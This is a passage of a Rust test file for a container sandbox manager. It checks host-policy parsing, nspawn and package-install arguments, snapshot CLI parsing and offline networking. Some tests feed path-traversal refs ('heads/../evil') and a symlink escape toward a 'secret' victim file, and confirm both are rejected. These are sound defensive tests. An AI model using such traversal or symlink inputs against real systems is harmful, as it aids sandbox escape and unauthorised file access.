        "projectBase": 100_000u64,
        "subnet": "10.200.0.0/16",
        "capacity": 8,
        "pool": 10_000_000_000u64,
        "maxPerUser": 4,
        "maxDisk": 1_000_000_000u64,
        "maxMemory": 2_000_000_000u64,
        "maxCpu": 400,
        "maxTasks": 512,
        "bases": [
            "/nix/store/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-aos-sandbox-base",
            "terrane:heads/aos-base",
            "terrane:private/team:heads/dev"
        ],
        "hostRegistry": reg_str,
        "attachRoots": ["~"],
        "secretRoots": ["~"],
        "socketRoots": ["~"],
        "destinations": [],
        "internet": false,
        "publishLow": 10_000,
        "publishHigh": 20_000,
        "init": "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-aos-sbx-init",
        "terrane": {
            "enabled": true,
            "store": "file:///var/lib/terrane",
            "ipcDir": "/run/terrane",
            "domains": ["public"],
            "issuers": []
        }
    });
    let mut policy = HostPolicy::from_json(&policy_json).expect("parse host policy");
    assert_eq!(policy.host_registry.as_deref(), Some(reg_str.as_str()));
    assert_eq!(
        policy
            .to_json()
            .get("hostRegistry")
            .and_then(|v| v.as_str()),
        Some(reg_str.as_str())
    );

    let with_reg = build_nspawn_argv("systemd-nspawn", &host, &spec, Some(&reg_str));
    let sep_idx = with_reg.iter().position(|a| a == "--").expect("-- sep");
    assert_eq!(
        with_reg.get(sep_idx - 1).map(String::as_str),
        Some(format!("--bind-ro={reg_str}:/run/host/registry").as_str())
    );
    let without_reg = build_nspawn_argv(
        "systemd-nspawn",
        &host,
        &spec,
        Some("/nonexistent/host/registry"),
    );
    assert!(
        !without_reg
            .iter()
            .any(|a| a.ends_with(":/run/host/registry"))
    );

    assert_eq!(
        build_apm_install_argv(&s(&["ripgrep", "jq"]), true),
        vec![
            "apm",
            "install",
            "--yes",
            "--registry",
            "file:///run/host/registry",
            "ripgrep",
            "jq"
        ]
    );
    assert_eq!(
        build_apm_install_argv(&s(&["ripgrep"]), false),
        vec!["apm", "install", "--yes", "ripgrep"]
    );

    // 4. Terrane base validation, policy enforcement, and `store_helper` base skipping.
    assert!(valid_terrane_base("terrane:heads/aos-base"));
    assert_eq!(
        parse_terrane_base("terrane:private/team:heads/dev"),
        Some(("private/team".to_string(), "heads/dev".to_string()))
    );
    assert!(!valid_terrane_base("terrane:heads/../escape"));
    assert!(valid_base("terrane:heads/aos-base"));

    spec.base = "terrane:heads/aos-base".to_string();
    assert!(spec.problems().is_empty());
    assert!(policy.allows_base(&spec.base));
    assert!(policy.refusals("/home/alice", false, &spec).is_empty());

    // Private domain not in `policy.terrane.domains` MUST be refused.
    spec.base = "terrane:private/team:heads/dev".to_string();
    assert!(!policy.allows_base(&spec.base));
    assert_eq!(
        policy.refusals("/home/alice", false, &spec),
        vec![Refusal::Base]
    );

    // Disabling Terrane refuses even approved `terrane:` bases.
    policy.terrane = TerranePolicy::default();
    spec.base = "terrane:heads/aos-base".to_string();
    assert!(!policy.allows_base(&spec.base));

    let sync_job = parse_store_sync_job(&json!({
        "desired": [],
        "base": "terrane:heads/aos-base",
    }))
    .expect("parse store sync job with terrane base");
    assert_eq!(sync_job.base, None);
    assert!(
        parse_store_sync_job(&json!({
            "desired": [],
            "base": "terrane:heads/../evil",
        }))
        .is_err()
    );

    // 5. `upper-meta.json` validation & `openat2(RESOLVE_BENEATH)` escape rejection.
    let escape_upper = tmp.path().join("escape-upper");
    let escape_outside = tmp.path().join("escape-outside");
    fs::create_dir_all(&escape_upper).expect("mkdir escape-upper");
    fs::create_dir_all(&escape_outside).expect("mkdir escape-outside");
    fs::write(escape_outside.join("victim"), b"secret").expect("write victim");
    std::os::unix::fs::symlink(&escape_outside, escape_upper.join("sym")).expect("symlink");
    let bad_meta = UpperMeta {
        schema: SNAPSHOT_SCHEMA.to_string(),
        entries: vec![UpperMetaEntry {
            path: "sym/victim".to_string(),
            whiteout: false,
            opaque: false,
            uid: 0,
            gid: 0,
            mode: 0o600,
        }],
    };
    assert!(replay_upper_meta(&escape_upper, &bad_meta).is_err());

    // 6. CLI parsing & wire decoding for `store install`, `snapshot publish`,
    //    `restore --from-terrane`, and `create --base terrane:...`.
    let install_inv = parse(&s(&[
        "store",
        "install",
        "dev",
        "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-ripgrep",
        "jq",
        "fd",
    ]))
    .expect("parse store install multi-arg");
    assert_eq!(install_inv.command.words, &["store", "install"]);
    assert_eq!(
        install_inv.args,
        vec!["dev", "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-ripgrep"]
    );
    assert_eq!(install_inv.rest, vec!["jq", "fd"]);

    let pub_inv = parse(&s(&[
        "snapshot",
        "publish",
        "dev",
        "snap1",
        "--to",
        "heads/snap1",
        "--domain",
        "private/team",
        "--json",
    ]))
    .expect("parse snapshot publish");
    assert_eq!(pub_inv.command.words, &["snapshot", "publish"]);
    assert_eq!(pub_inv.command.sends, "snapshot-publish");
    assert_eq!(pub_inv.args, vec!["dev", "snap1"]);
    assert!(
        pub_inv
            .flags
            .iter()
            .any(|(k, v)| k == "to" && v.as_deref() == Some("heads/snap1"))
    );
    assert!(
        pub_inv
            .flags
            .iter()
            .any(|(k, v)| k == "domain" && v.as_deref() == Some("private/team"))
    );

    let restore_local = parse(&s(&["restore", "dev", "snap1"])).expect("parse local restore");
    assert_eq!(restore_local.args, vec!["dev", "snap1"]);

    let restore_terrane = parse(&s(&[
        "restore",
        "dev",
        "--from-terrane",
        "heads/snap1",
        "--domain",
        "public",
        "--json",
    ]))
    .expect("parse terrane restore");
    assert_eq!(restore_terrane.args, vec!["dev"]);
    assert!(
        restore_terrane
            .flags
            .iter()
            .any(|(k, v)| k == "from-terrane" && v.as_deref() == Some("heads/snap1"))
    );

    let create_terrane = parse(&s(&["create", "dev", "--base", "terrane:heads/aos-base"]))
        .expect("parse create with terrane base");
    assert!(
        create_terrane
            .flags
            .iter()
            .any(|(k, v)| k == "base" && v.as_deref() == Some("terrane:heads/aos-base"))
    );

    let pub_req = Request::from_json(&json!({
        "version": 1,
        "do": "snapshot-publish",
        "sandbox": 42,
        "name": "snap1",
        "to": "heads/snap1",
        "domain": "public",
    }))
    .expect("decode snapshot-publish request");
    assert_eq!(
        pub_req,
        Request::SnapshotPublish {
            id: 42,
            name: "snap1".to_string()
        }
    );
    assert_eq!(pub_req.kind(), RequestKind::Operate(42, Op::Export));

    let restore_req = Request::from_json(&json!({
        "version": 1,
        "do": "restore",
        "sandbox": 42,
        "from_terrane": {"ref": "heads/snap1", "domain": "public"},
    }))
    .expect("decode terrane restore request");
    assert_eq!(
        restore_req,
        Request::Restore {
            id: 42,
            name: "heads/snap1".to_string()
        }
    );
}

#[test]
fn phase3_ephemeral_init_mode_and_offline_netns_contract() {
    use aos_sandbox::net_helper::parse_net_up_job;
    use aos_sandbox_core::spec::{InitMode, Limits, Network, Spec};
    use aos_sandbox_core::unit::{UnitHost, argv as unit_argv};
    use serde_json::json;

    let mut spec = Spec {
        version: 1,
        name: "build-worker".to_string(),
        base: "/nix/store/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-aos-sandbox-base".to_string(),
        roots: Vec::new(),
        limits: Limits {
            memory: 512 * 1024 * 1024,
            cpu: 200,
            tasks: 256,
            disk: 256 * 1024 * 1024,
        },
        fuse: false,
        kvm: false,
        network: Network::default(),
        attachments: Vec::new(),
        secrets: Vec::new(),
        sockets: Vec::new(),
        caches: Vec::new(),
        user: 0,
        group: 0,
        workdir: "/work".to_string(),
        env: Vec::new(),
        init_mode: InitMode::Ephemeral,
        nesting: aos_sandbox_core::nesting::NestingSpec::default(),
    };

    assert!(spec.network.is_offline());
    let serialized = spec.to_json();
    assert_eq!(serialized.get("initMode"), Some(&json!("ephemeral")));
    let roundtrip = Spec::from_json(&serialized).expect("roundtrip ephemeral spec");
    assert_eq!(roundtrip.init_mode, InitMode::Ephemeral);

    let host = UnitHost {
        id: 77,
        slot: 1,
        uid_base: 1_073_741_824,
        init: "/nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-aos-sbx-init".to_string(),
    };
    let eph_argv = unit_argv(&host, &spec);
    assert_eq!(eph_argv.last().map(String::as_str), Some("--ephemeral"));

    // Default `Systemd` mode omits `initMode` from JSON and `--ephemeral` from argv.
    spec.init_mode = InitMode::Systemd;
    assert!(spec.to_json().get("initMode").is_none());
    let sys_argv = unit_argv(&host, &spec);
    assert_eq!(
        sys_argv.last().map(String::as_str),
        Some(host.init.as_str())
    );

    // Offline net-up job skips IPv4/nftables fields cleanly.
    let offline_job = parse_net_up_job(&json!({"offline": true})).expect("parse offline net job");
    assert!(offline_job.offline);
    assert!(offline_job.script.is_empty());
}
